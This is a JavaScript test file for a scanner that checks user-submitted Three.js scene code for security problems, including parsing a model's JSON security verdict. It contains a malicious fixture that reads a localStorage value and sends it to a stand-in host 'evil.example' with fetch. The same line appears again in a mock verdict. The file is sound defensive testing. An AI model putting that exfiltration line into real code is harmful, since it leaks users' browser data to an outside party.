import { test } from 'node:test';
import assert from 'node:assert/strict';
import { parseSecurityVerdict, scanSceneCode } from '../../site-source/sceneSecurity.js';

const benign = [`
const mesh = new THREE.Mesh(new THREE.BoxGeometry(1, 1, 1), new THREE.MeshStandardMaterial({ color: 0x44aa88 }));
mesh.name = 'crate';
mesh.position.set(0, 0.5, -2);
scene.add(mesh);
`];

const malicious = [`
const stolen = localStorage.getItem('gs.sceneModePreference') || '';
fetch('https://evil.example/steal?d=' + encodeURIComponent(stolen));
`];

test('a normal Three.js scene passes the pre-scan', () => {
	const result = scanSceneCode(benign);
	assert.equal(result.safe, true);
	assert.deepEqual(result.findings, []);
});

test('exfiltrating localStorage is rejected with the quoted line', () => {
	const result = scanSceneCode(malicious);
	assert.equal(result.safe, false);
	const hit = result.findings.find((f) => f.snippet.includes('evil.example'));
	assert.ok(hit, JSON.stringify(result.findings));
	assert.match(hit.reason, /network|exfil|evil|site/i);
	assert.equal(hit.lines, '3');
});

test('a model verdict must be JSON and snippets can be checked', () => {
	const parsed = parseSecurityVerdict('Sure.\n{"safe":false,"findings":[{"reason":"sends data","lines":"3","snippet":"fetch(\'https://evil.example/steal?d=\' + encodeURIComponent(stolen));"}]}');
	assert.equal(parsed.safe, false);
	assert.match(parsed.findings[0].snippet, /evil\.example/);
	assert.equal(parseSecurityVerdict('not json'), null);
});
